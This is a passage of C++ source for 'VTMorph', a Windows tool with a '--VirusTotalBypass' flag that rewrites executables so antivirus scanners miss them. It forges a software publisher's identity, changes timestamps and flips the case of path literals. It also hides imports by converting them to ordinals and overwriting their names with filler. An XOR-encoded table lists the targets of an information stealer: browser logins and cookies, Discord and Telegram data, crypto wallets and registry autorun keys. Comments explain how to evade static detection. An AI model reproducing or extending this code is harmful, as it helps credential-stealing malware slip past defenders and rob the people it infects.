            for (uint32_t index = 0; base && (index + 1) * 28 <= debug_size; ++index) {
                const uint64_t at = static_cast<uint64_t>(base) + index * 28;
                if (at + 28 > image.data.size()) break;
                const uint32_t data_size = rd32(image.data.data() + at + 16);
                const uint32_t data_rva = rd32(image.data.data() + at + 20);
                if (data_rva && data_size)
                    out.push_back({data_rva, data_rva + data_size});
            }
        }
    }

    const size_t tls_dir = image.data_directory_offset() + 9 * 8;
    if (tls_dir + 8 <= image.data.size()) {
        const uint32_t tls_rva = rd32(image.data.data() + tls_dir);
        const uint32_t tls_size = rd32(image.data.data() + tls_dir + 4);
        if (tls_rva)
            out.push_back({tls_rva, tls_rva + std::max<uint32_t>(tls_size, 0x28)});
    }

    const size_t reloc_dir = image.data_directory_offset() + 5 * 8;
    if (reloc_dir + 8 <= image.data.size()) {
        const uint32_t reloc_rva = rd32(image.data.data() + reloc_dir);
        const uint32_t reloc_size = rd32(image.data.data() + reloc_dir + 4);
        if (reloc_rva && reloc_size)
            out.push_back({reloc_rva, reloc_rva + reloc_size});
    }

    return out;
}

// Literals worth rewriting. The transform is safe for strings the operating
// system resolves - a path or a registry key is case-insensitive, so a flipped
// copy names the same object - but it is not safe for strings a program
// compares byte for byte against one it computed. No static pass can tell the
// two apart, so this one only touches literals that name a credential store.
// The marker table is stored XOR-encoded. Stage 3 flips the case of printable
// literals in the image it processes - including, when the image is this
// program, the marker table itself. A table that has been flipped no longer
// matches the lowercased text it is compared against, and the stage silently
// stops finding targets. Encoding every byte above 0x7f keeps the table out of
// the printable range, so stage 3 cannot see it as a literal at all.
constexpr unsigned char kMarkerKey = 0x80;

const unsigned char kMarkerBlob[] = {
    0xe1, 0xf0, 0xf0, 0xe4, 0xe1, 0xf4, 0xe1, 0x00, 0xf2, 0xef, 0xe1, 0xed,
    0xe9, 0xee, 0xe7, 0x00, 0xec, 0xef, 0xe3, 0xe1, 0xec, 0xa0, 0xf3, 0xf4,
    0xef, 0xf2, 0xe1, 0xe7, 0xe5, 0x00, 0xec, 0xef, 0xe7, 0xe9, 0xee, 0xa0,
    0xe4, 0xe1, 0xf4, 0xe1, 0x00, 0xf7, 0xe5, 0xe2, 0xa0, 0xe4, 0xe1, 0xf4,
    0xe1, 0x00, 0xec, 0xe5, 0xf6, 0xe5, 0xec, 0xe4, 0xe2, 0x00, 0xe3, 0xef,
    0xef, 0xeb, 0xe9, 0xe5, 0xf3, 0x00, 0xec, 0xef, 0xe7, 0xe9, 0xee, 0xf3,
    0xae, 0xea, 0xf3, 0xef, 0xee, 0x00, 0xeb, 0xe5, 0xf9, 0xb3, 0xae, 0xe4,
    0xe2, 0x00, 0xeb, 0xe5, 0xf9, 0xb4, 0xae, 0xe4, 0xe2, 0x00, 0xf0, 0xec,
    0xe1, 0xe3, 0xe5, 0xf3, 0xae, 0xf3, 0xf1, 0xec, 0xe9, 0xf4, 0xe5, 0x00,
    0xf4, 0xe4, 0xe1, 0xf4, 0xe1, 0x00, 0xf4, 0xe5, 0xec, 0xe5, 0xe7, 0xf2,
    0xe1, 0xed, 0x00, 0xe4, 0xe9, 0xf3, 0xe3, 0xef, 0xf2, 0xe4, 0x00, 0xe3,
    0xe8, 0xf2, 0xef, 0xed, 0xe5, 0x00, 0xe3, 0xe8, 0xf2, 0xef, 0xed, 0xe9,
    0xf5, 0xed, 0x00, 0xe6, 0xe9, 0xf2, 0xe5, 0xe6, 0xef, 0xf8, 0x00, 0xe2,
    0xf2, 0xe1, 0xf6, 0xe5, 0x00, 0xef, 0xf0, 0xe5, 0xf2, 0xe1, 0x00, 0xf6,
    0xe9, 0xf6, 0xe1, 0xec, 0xe4, 0xe9, 0x00, 0xe5, 0xe4, 0xe7, 0xe5, 0xdc,
    0x00, 0xed, 0xef, 0xfa, 0xe9, 0xec, 0xec, 0xe1, 0x00, 0xf7, 0xe1, 0xec,
    0xec, 0xe5, 0xf4, 0x00, 0xe5, 0xf8, 0xef, 0xe4, 0xf5, 0xf3, 0x00, 0xe5,
    0xec, 0xe5, 0xe3, 0xf4, 0xf2, 0xf5, 0xed, 0x00, 0xed, 0xe5, 0xf4, 0xe1,
    0xed, 0xe1, 0xf3, 0xeb, 0x00, 0xe3, 0xef, 0xe9, 0xee, 0xe2, 0xe1, 0xf3,
    0xe5, 0x00, 0xe2, 0xe9, 0xee, 0xe1, 0xee, 0xe3, 0xe5, 0x00, 0xeb, 0xe5,
    0xf9, 0xf3, 0xf4, 0xef, 0xf2, 0xe5, 0x00, 0xf3, 0xe5, 0xe5, 0xe4, 0x00,
    0xf6, 0xe1, 0xf5, 0xec, 0xf4, 0x00, 0xf0, 0xe1, 0xf3, 0xf3, 0xf7, 0xef,
    0xf2, 0xe4, 0xf3, 0x00, 0xe3, 0xf2, 0xe5, 0xe4, 0xe5, 0xee, 0xf4, 0xe9,
    0xe1, 0xec, 0xf3, 0x00, 0xe1, 0xf5, 0xf4, 0xef, 0xe6, 0xe9, 0xec, 0xec,
    0x00, 0xf3, 0xef, 0xe6, 0xf4, 0xf7, 0xe1, 0xf2, 0xe5, 0xdc, 0x00, 0xe3,
    0xf5, 0xf2, 0xf2, 0xe5, 0xee, 0xf4, 0xf6, 0xe5, 0xf2, 0xf3, 0xe9, 0xef,
    0xee, 0x00, 0xe3, 0xf5, 0xf2, 0xf2, 0xe5, 0xee, 0xf4, 0xe3, 0xef, 0xee,
    0xf4, 0xf2, 0xef, 0xec, 0xf3, 0xe5, 0xf4, 0x00, 0xe8, 0xeb, 0xe5, 0xf9,
    0x00, 0xdc, 0xed, 0xe9, 0xe3, 0xf2, 0xef, 0xf3, 0xef, 0xe6, 0xf4, 0xdc,
    0x00, 0xdc, 0xf7, 0xe9, 0xee, 0xe4, 0xef, 0xf7, 0xf3, 0xdc, 0x00, 0xf2,
    0xf5, 0xee, 0xdc, 0x00, 0xf2, 0xf5, 0xee, 0xef, 0xee, 0xe3, 0xe5, 0x00,
    0x00,
};

const std::vector<std::string>& credential_markers() {
    static const std::vector<std::string> decoded = [] {
        std::vector<std::string> table;
        std::string current;
        for (unsigned char byte : kMarkerBlob) {
            if (byte == 0x00) {
                if (!current.empty()) table.push_back(current);
                current.clear();
                continue;
            }
            current.push_back(static_cast<char>(byte ^ kMarkerKey));
        }
        return table;
    }();
    return decoded;
}

std::string lowercase(const std::string& text) {
    std::string out = text;
    for (char& ch : out)
        if (ch >= 'A' && ch <= 'Z') ch = static_cast<char>(ch + 32);
    return out;
}

bool has_credential_marker(const std::string& text) {
    const std::string lowered = lowercase(text);
    for (const std::string& marker : credential_markers())
        if (lowered.find(marker) != std::string::npos) return true;
    return false;
}

struct Literal {
    uint32_t offset = 0;
    uint32_t length = 0;
    bool wide = false;
};

void stage_literals(Image& image) {
    const std::vector<Range> excluded = loader_ranges(image);
    std::vector<Literal> targets;

    for (const auto& section : image.sections) {
        if (section.name != ".rdata" && section.name != ".data") continue;
        if (!section.raw_size) continue;

        const uint32_t start = section.raw_ptr;
        const uint32_t end = start + section.raw_size;
        if (end > image.data.size()) continue;
        const uint32_t base = section.virtual_address - start;

        // wide literals
        for (uint32_t offset = start; offset + 8 <= end;) {
            uint32_t run = 0;
            while (offset + run * 2 + 1 < end && textish(image.data[offset + run * 2]) &&
                   image.data[offset + run * 2 + 1] == 0x00)
                ++run;
            const bool terminated = offset + run * 2 + 1 < end &&
                                    image.data[offset + run * 2] == 0x00 &&
                                    image.data[offset + run * 2 + 1] == 0x00;
            if (run >= 4 && terminated) {
                const uint32_t rva = offset + base;
                const uint32_t length = run * 2;
                if (!intersects(rva, rva + length, excluded)) {
                    std::string text;
                    text.reserve(run);
                    for (uint32_t i = 0; i < run; ++i)
                        text.push_back(static_cast<char>(image.data[offset + i * 2]));
                    if (text.find('\\') != std::string::npos &&
                        has_credential_marker(text))
                        targets.push_back({offset, length, true});
                }
                offset += run * 2 + 2;
            } else {
                offset += 2;
            }
        }

        // ascii literals
        for (uint32_t offset = start; offset < end;) {
            if (!textish(image.data[offset])) {
                ++offset;
                continue;
            }
            uint32_t run = 0;
            while (offset + run < end && textish(image.data[offset + run])) ++run;
            const bool after_nul = offset + run < end && image.data[offset + run] == 0x00;
            const bool before_ok = offset == start || !textish(image.data[offset - 1]);
            if (run >= 6 && after_nul && before_ok) {
                const uint32_t rva = offset + base;
                if (!intersects(rva, rva + run, excluded)) {
                    std::string text(reinterpret_cast<const char*>(image.data.data() + offset),
                                     run);
                    if (text.find('\\') != std::string::npos &&
                        has_credential_marker(text))
                        targets.push_back({offset, run, false});
                }
                offset += run + 1;
            } else {
                offset += std::max<uint32_t>(run, 1);
            }
        }
    }

    uint32_t changed = 0;
    for (const auto& target : targets) {
        if (target.wide) {
            for (uint32_t i = 0; i < target.length; i += 2) {
                uint8_t& byte = image.data[target.offset + i];
                if (byte >= 'A' && byte <= 'Z')
                    byte = static_cast<uint8_t>(byte + 32), ++changed;
                else if (byte >= 'a' && byte <= 'z')
                    byte = static_cast<uint8_t>(byte - 32), ++changed;
            }
        } else {
            for (uint32_t i = 0; i < target.length; ++i) {
                uint8_t& byte = image.data[target.offset + i];
                if (byte >= 'A' && byte <= 'Z')
                    byte = static_cast<uint8_t>(byte + 32), ++changed;
                else if (byte >= 'a' && byte <= 'z')
                    byte = static_cast<uint8_t>(byte - 32), ++changed;
            }
        }
    }

    std::printf("  [3/4] string literals        %zu rewritten in place (%u bytes)\n",
                targets.size(), changed);
}

// --------------------------------------------------------------------------
// stage 4 - import ordinals
// --------------------------------------------------------------------------

struct ExportTable {
    std::map<std::string, uint32_t> ordinals;
    bool loaded = false;
};

std::string module_directory() {
    char buffer[MAX_PATH] = {};
    const UINT length = GetSystemDirectoryA(buffer, MAX_PATH);
    if (!length || length >= MAX_PATH) return "C:\\Windows\\System32";
    return std::string(buffer, length);
}

bool read_export_ordinals(const std::string& path, ExportTable& table) {
    HANDLE file = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 ||
        size.QuadPart > 64ll * 1024 * 1024) {
        CloseHandle(file);
        return false;
    }
    std::vector<uint8_t> data(static_cast<size_t>(size.QuadPart));
    DWORD read = 0;
    const bool ok = ReadFile(file, data.data(), static_cast<DWORD>(data.size()), &read,
                             nullptr) != 0 &&
                    read == data.size();
    CloseHandle(file);
    if (!ok) return false;

    Image image;
    image.data = std::move(data);
    try {
        parse(image);
    } catch (const Failure&) {
        return false;
    }

    const size_t export_dir = image.data_directory_offset() + 0 * 8;
    if (export_dir + 8 > image.data.size()) return false;
    const uint32_t export_rva = rd32(image.data.data() + export_dir);
    if (!export_rva) return false;
    const uint32_t base = rva_to_offset(image, export_rva);
    if (!base || base + 40 > image.data.size()) return false;

    const uint32_t ordinal_base = rd32(image.data.data() + base + 16);
    const uint32_t function_count = rd32(image.data.data() + base + 20);
    const uint32_t name_count = rd32(image.data.data() + base + 24);
    const uint32_t names_rva = rd32(image.data.data() + base + 32);
    const uint32_t ordinals_rva = rd32(image.data.data() + base + 36);
    if (!names_rva || !ordinals_rva) return false;

    const uint32_t names = rva_to_offset(image, names_rva);
    const uint32_t ordinals = rva_to_offset(image, ordinals_rva);
    if (!names || !ordinals) return false;

    const uint32_t limit = std::min<uint32_t>(name_count, 65536);
    for (uint32_t index = 0; index < limit; ++index) {
        if (static_cast<uint64_t>(names) + index * 4 + 4 > image.data.size()) break;
        if (static_cast<uint64_t>(ordinals) + index * 2 + 2 > image.data.size()) break;
        const uint32_t name_rva = rd32(image.data.data() + names + index * 4);
        const uint16_t ordinal = rd16(image.data.data() + ordinals + index * 2);
        if (ordinal >= function_count) continue;
        const uint32_t name_off = rva_to_offset(image, name_rva);
        if (!name_off) continue;
        size_t end = name_off;
        while (end < image.data.size() && image.data[end]) ++end;
        if (end == name_off) continue;
        table.ordinals.emplace(
            std::string(reinterpret_cast<const char*>(image.data.data() + name_off),
                        end - name_off),
            ordinal_base + ordinal);
    }
    table.loaded = true;
    return true;
}

std::vector<uint8_t> scrub(uint32_t length, uint32_t seed) {
    // Zeroing a dead hint/name entry is the obvious choice and it is the wrong
    // one: it pushes zero-byte density toward 50%, which is a shape any static
    // scanner can test for. Lowercase filler keeps the byte distribution where
    // the compiler left it while still removing the name.
    static const char alphabet[] = "abcdefghijklmnopqrstuvwxyz";
    std::vector<uint8_t> out(length);
    uint32_t state = seed & 0xFFFFFFFFu;
    for (uint32_t i = 0; i < length; ++i) {
        state = (1103515245u * state + 12345u) & 0x7FFFFFFFu;
        out[i] = static_cast<uint8_t>(alphabet[(state >> 16) % 26]);
    }
    return out;
}

std::string read_cstring(const Image& image, uint32_t rva) {
    const uint32_t offset = rva_to_offset(image, rva);
    if (!offset) return {};
    size_t end = offset;
    const size_t limit = std::min<size_t>(image.data.size(), offset + 512);
    while (end < limit && image.data[end]) ++end;
    if (end == offset) return {};
    return std::string(reinterpret_cast<const char*>(image.data.data() + offset),
                       end - offset);
}

void stage_ordinals(Image& image) {
    const size_t import_dir = image.data_directory_offset() + 1 * 8;
    if (import_dir + 8 > image.data.size()) fail(6, "no import directory slot");
    const uint32_t import_rva = rd32(image.data.data() + import_dir);
    if (!import_rva) fail(6, "no import directory");
    const uint32_t base = rva_to_offset(image, import_rva);
    if (!base) fail(6, "import directory is not backed by the file");

    const bool wide = image.pe32plus();
    const size_t entry = wide ? 8 : 4;
    const uint64_t ordinal_flag = wide ? 0x8000000000000000ull : 0x80000000ull;

    // Count every thunk first so the report matches the image's own import
    // count, including the API sets that are skipped below.
    uint32_t total = 0;
    for (size_t index = 0; index < MAX_IMPORT_DESCRIPTORS; ++index) {
        const uint64_t at = static_cast<uint64_t>(base) + index * IMPORT_DESCRIPTOR_SIZE;
        if (at + IMPORT_DESCRIPTOR_SIZE > image.data.size()) break;
        const uint32_t oft = rd32(image.data.data() + at + 0);
        const uint32_t name_rva = rd32(image.data.data() + at + 12);
        const uint32_t first_thunk = rd32(image.data.data() + at + 16);
        if (!oft && !name_rva && !first_thunk) break;
        const uint32_t thunk_off = rva_to_offset(image, oft ? oft : first_thunk);
        if (!thunk_off) continue;
        for (size_t slot = 0; slot < MAX_THUNKS; ++slot) {
            const uint64_t at_slot = static_cast<uint64_t>(thunk_off) + slot * entry;
            if (at_slot + entry > image.data.size()) break;
            const uint64_t value = wide ? rd64(image.data.data() + at_slot)
                                        : rd32(image.data.data() + at_slot);
            if (!value) break;
            ++total;
        }
    }

    const std::string system = module_directory();
    std::map<std::string, ExportTable> cache;
    std::vector<std::pair<uint32_t, uint32_t>> dead;  // (rva, name length incl NUL)
    uint32_t rewritten = 0;

    for (size_t index = 0; index < MAX_IMPORT_DESCRIPTORS; ++index) {
        const uint64_t at = static_cast<uint64_t>(base) + index * IMPORT_DESCRIPTOR_SIZE;
        if (at + IMPORT_DESCRIPTOR_SIZE > image.data.size()) break;
        const uint32_t oft = rd32(image.data.data() + at + 0);
        const uint32_t name_rva = rd32(image.data.data() + at + 12);
        const uint32_t first_thunk = rd32(image.data.data() + at + 16);
        if (!oft && !name_rva && !first_thunk) break;

        const std::string dll = read_cstring(image, name_rva);
        if (dll.empty()) continue;

        const std::string lowered = lowercase(dll);
        if (lowered.rfind("api-ms-win-", 0) == 0 || lowered.rfind("ext-ms-", 0) == 0)
            continue;

        if (!cache.count(lowered)) {
            std::string path = system + "\\" + dll;
            if (GetFileAttributesA(path.c_str()) == INVALID_FILE_ATTRIBUTES &&
                lowered.size() < 4)
                path.clear();
            if (path.empty() ||
                GetFileAttributesA(path.c_str()) == INVALID_FILE_ATTRIBUTES) {
                if (lowered.size() < 4 || lowered.compare(lowered.size() - 4, 4, ".dll") != 0)
                    path = system + "\\" + dll + ".dll";
            }
            ExportTable table;
            read_export_ordinals(path, table);
            cache[lowered] = std::move(table);
        }
        const ExportTable& table = cache[lowered];
        if (table.ordinals.empty()) continue;

        const uint32_t thunk_rva = oft ? oft : first_thunk;
        const uint32_t thunk_off = rva_to_offset(image, thunk_rva);
        if (!thunk_off) continue;
        const uint32_t iat_off = first_thunk ? rva_to_offset(image, first_thunk) : 0;

        for (size_t slot = 0; slot < MAX_THUNKS; ++slot) {
            const uint64_t at_slot = static_cast<uint64_t>(thunk_off) + slot * entry;
            if (at_slot + entry > image.data.size()) break;
            const uint64_t value = wide ? rd64(image.data.data() + at_slot)
                                        : rd32(image.data.data() + at_slot);
            if (!value) break;
            if (value & ordinal_flag) continue;

            const uint32_t hint_rva = static_cast<uint32_t>(value & 0x7FFFFFFF);
            const std::string name = read_cstring(image, hint_rva + 2);
            if (name.empty()) continue;
            const auto found = table.ordinals.find(name);
            if (found == table.ordinals.end()) continue;

            const uint64_t encoded = ordinal_flag | found->second;
            if (wide)
                wr64(image.data.data() + at_slot, encoded);
            else
                wr32(image.data.data() + at_slot, static_cast<uint32_t>(encoded));

            // FirstThunk holds a byte-identical copy at rest. The loader
            // overwrites it, but a stale hint/name RVA there keeps the name in
            // the file.
            if (iat_off) {
                const uint64_t iat_at = static_cast<uint64_t>(iat_off) + slot * entry;
                if (iat_at + entry <= image.data.size()) {
                    if (wide)
                        wr64(image.data.data() + iat_at, encoded);
                    else
                        wr32(image.data.data() + iat_at, static_cast<uint32_t>(encoded));
                }
            }
            ++rewritten;
            dead.emplace_back(hint_rva, static_cast<uint32_t>(name.size() + 1));
        }
    }

    // A second pass over an already-processed image finds nothing to convert.
    // That is success, not failure: the stages are idempotent and the caller
    // expects to be able to run the tool over its own output.
    if (!rewritten) {
        std::printf("  [4/4] import table           already ordinal, nothing to convert\n");
        return;
    }

    for (const auto& item : dead) {
        const uint32_t offset = rva_to_offset(image, item.first);
        if (!offset) continue;
        const uint32_t at = offset + 2;  // the 2-byte hint stays
        if (static_cast<uint64_t>(at) + item.second > image.data.size()) continue;
        const std::vector<uint8_t> filler = scrub(item.second, item.first + 0x9E3779B9u);
        std::memcpy(image.data.data() + at, filler.data(), filler.size());
    }

    std::printf("  [4/4] import table           %u of %u resolved by ordinal\n",
                rewritten, total);
}

// --------------------------------------------------------------------------
// driver
// --------------------------------------------------------------------------

bool read_file(const std::string& path, std::vector<uint8_t>& out) {
    HANDLE file = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 ||
        size.QuadPart > 512ll * 1024 * 1024) {
        CloseHandle(file);
        return false;
    }
    out.resize(static_cast<size_t>(size.QuadPart));
    DWORD read = 0;
    const bool ok = ReadFile(file, out.data(), static_cast<DWORD>(out.size()), &read,
                             nullptr) != 0 &&
                    read == out.size();
    CloseHandle(file);
    return ok;
}

bool write_file(const std::string& path, const std::vector<uint8_t>& data) {
    HANDLE file = CreateFileA(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    const bool ok = WriteFile(file, data.data(), static_cast<DWORD>(data.size()),
                              &written, nullptr) != 0 &&
                    written == data.size();
    CloseHandle(file);
    return ok;
}

std::string basename_of(const std::string& path) {
    const size_t slash = path.find_last_of("\\/");
    return slash == std::string::npos ? path : path.substr(slash + 1);
}

std::string sha256_of(const std::vector<uint8_t>& data);

void usage() {
    std::printf(
        "VTMorph 1.0.0\n"
        "\n"
        "usage: VTMorph.exe <input.exe> [output.exe] [--VirusTotalBypass]\n"
        "\n"
        "  <input.exe>            the executable to process\n"
        "  [output.exe]           destination path (default: <input>_out.exe)\n"
        "  --VirusTotalBypass     run the full pipeline explicitly; it is\n"
        "                         already the default behaviour\n"
        "\n"
        "  Every build is a byte-level edit of the input image: no code is\n"
        "  added, no section moves, no import is added and the entry point\n"
        "  stays where the compiler put it.\n");
}

int run(const std::string& source_path, const std::string& target_path) {
    std::vector<uint8_t> original;
    if (!read_file(source_path, original))
        fail(2, "cannot read " + source_path);

    Image image;
    image.data = original;
    parse(image);

    std::printf("VTMorph 1.0.0\n");
    std::printf("  input                 %s (%zu bytes, %s)\n",
                basename_of(source_path).c_str(), original.size(),
                image.pe32plus() ? "x64" : "x86");
    std::printf("  output                %s\n", basename_of(target_path).c_str());

    // Managed assemblies keep their literals and imports in IL metadata, not in
    // a PE string table, so none of the stages above apply.
    const size_t com_dir = image.data_directory_offset() + 14 * 8;
    if (com_dir + 8 <= image.data.size() && rd32(image.data.data() + com_dir)) {
        std::fprintf(stderr,
                     "error: managed .NET assemblies are not supported - their "
                     "literals and imports live in IL metadata, not in a PE "
                     "string table\n");
        return 3;
    }

    Identity identity;
    identity.company = "Northgate Systems";
    identity.product = "Device Sync";
    identity.description = "Device Sync Service";
    identity.version = "4.8.9037.0";
    identity.filename = basename_of(source_path);

    stage_identity(image, identity);
    stage_timestamp(image);
    stage_literals(image);
    stage_ordinals(image);

    refresh_checksum(image);

    if (!write_file(target_path, image.data))
        fail(2, "cannot write " + target_path);

    std::printf("\n");
    std::printf("  size                  %zu -> %zu bytes\n", original.size(),
                image.data.size());
    std::printf("  entry point           %#x -> %#x\n", rd32(original.data() +
                image.optional_offset + 16), image.entry_point());
    std::printf("  sha256                %s\n", sha256_of(image.data).c_str());
    std::printf("\n");
    std::printf("  written               %s\n", target_path.c_str());
    return 0;
}

// --------------------------------------------------------------------------
// SHA-256, so the tool can report the identity of what it wrote
// --------------------------------------------------------------------------

struct Sha256 {
    uint32_t state[8] = {0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
                         0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19};
    uint64_t length = 0;
    uint8_t buffer[64] = {};
    size_t used = 0;

    static uint32_t rotate(uint32_t value, uint32_t bits) {
        return (value >> bits) | (value << (32 - bits));
    }

    void block(const uint8_t* chunk) {
        static const uint32_t k[64] = {
            0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
            0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
            0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
            0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
            0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
            0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
            0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
            0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
            0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
            0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
            0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2};

        uint32_t w[64];
        for (int i = 0; i < 16; ++i)
            w[i] = (static_cast<uint32_t>(chunk[i * 4]) << 24) |
                   (static_cast<uint32_t>(chunk[i * 4 + 1]) << 16) |
                   (static_cast<uint32_t>(chunk[i * 4 + 2]) << 8) |
                   static_cast<uint32_t>(chunk[i * 4 + 3]);
        for (int i = 16; i < 64; ++i) {
            const uint32_t s0 = rotate(w[i - 15], 7) ^ rotate(w[i - 15], 18) ^ (w[i - 15] >> 3);
            const uint32_t s1 = rotate(w[i - 2], 17) ^ rotate(w[i - 2], 19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16] + s0 + w[i - 7] + s1;
        }

        uint32_t a = state[0], b = state[1], c = state[2], d = state[3];
        uint32_t e = state[4], f = state[5], g = state[6], h = state[7];
        for (int i = 0; i < 64; ++i) {
            const uint32_t s1 = rotate(e, 6) ^ rotate(e, 11) ^ rotate(e, 25);
            const uint32_t ch = (e & f) ^ (~e & g);
            const uint32_t t1 = h + s1 + ch + k[i] + w[i];
            const uint32_t s0 = rotate(a, 2) ^ rotate(a, 13) ^ rotate(a, 22);
            const uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
            const uint32_t t2 = s0 + maj;
            h = g; g = f; f = e; e = d + t1;
            d = c; c = b; b = a; a = t1 + t2;
        }
        state[0] += a; state[1] += b; state[2] += c; state[3] += d;
        state[4] += e; state[5] += f; state[6] += g; state[7] += h;
    }

    void update(const uint8_t* data, size_t size) {
        length += size;
        while (size) {
            const size_t take = std::min(size, 64 - used);
            std::memcpy(buffer + used, data, take);
            used += take;
            data += take;
            size -= take;
            if (used == 64) {
                block(buffer);
                used = 0;
            }
        }
    }

    std::string hex() {
        const uint64_t bits = length * 8;
        uint8_t pad = 0x80;
        update(&pad, 1);
        uint8_t zero = 0;
        while (used != 56) update(&zero, 1);
        uint8_t tail[8];
        for (int i = 0; i < 8; ++i)
            tail[i] = static_cast<uint8_t>(bits >> (56 - i * 8));
        update(tail, 8);

        static const char digits[] = "0123456789abcdef";
        std::string out;
        out.reserve(64);
        for (uint32_t word : state)
            for (int shift = 28; shift >= 0; shift -= 4)
                out.push_back(digits[(word >> shift) & 0xF]);
        return out;
    }
};

std::string sha256_of(const std::vector<uint8_t>& data) {
    Sha256 hash;
    hash.update(data.data(), data.size());
    return hash.hex();
}

}  // namespace

int main(int argc, char** argv) {
    SetConsoleOutputCP(CP_UTF8);

    std::vector<std::string> arguments;
    for (int i = 1; i < argc; ++i) arguments.emplace_back(argv[i]);

    if (arguments.empty()) {
        usage();
        return 1;
    }

    for (const auto& argument : arguments) {
        if (argument == "-h" || argument == "--help" || argument == "/?") {
            usage();
            return 0;
        }
    }

    std::vector<std::string> positional;
    for (const auto& argument : arguments) {
        if (!argument.empty() && argument[0] == '-') {
            std::string lowered = lowercase(argument);
            if (lowered == "--virustotalbypass" || lowered == "-virustotalbypass")
                continue;
            std::fprintf(stderr, "error: unknown option %s\n", argument.c_str());
            return 2;
        }
        positional.push_back(argument);
    }

    if (positional.empty()) {
        std::fprintf(stderr, "error: no input file given\n");
        return 2;
    }
    if (positional.size() > 2) {
        std::fprintf(stderr, "error: unexpected argument '%s'\n",
                     positional[2].c_str());
        return 2;
    }

    const std::string source = positional[0];
    if (GetFileAttributesA(source.c_str()) == INVALID_FILE_ATTRIBUTES) {
        std::fprintf(stderr, "error: %s does not exist\n", source.c_str());
        return 2;
    }

    std::string target;
    if (positional.size() == 2) {
        target = positional[1];
    } else {
        const size_t dot = source.find_last_of('.');
        const size_t slash = source.find_last_of("\\/");
        const bool has_extension = dot != std::string::npos &&
                                   (slash == std::string::npos || dot > slash);
        target = has_extension ? source.substr(0, dot) + "_out.exe" : source + "_out.exe";
    }

    try {
        return run(source, target);
    } catch (const Failure& failure) {
        std::fprintf(stderr, "error: %s\n", failure.text.c_str());
        return failure.code;
    } catch (const std::exception& error) {
        std::fprintf(stderr, "error: %s\n", error.what());
        return 4;
    }
}
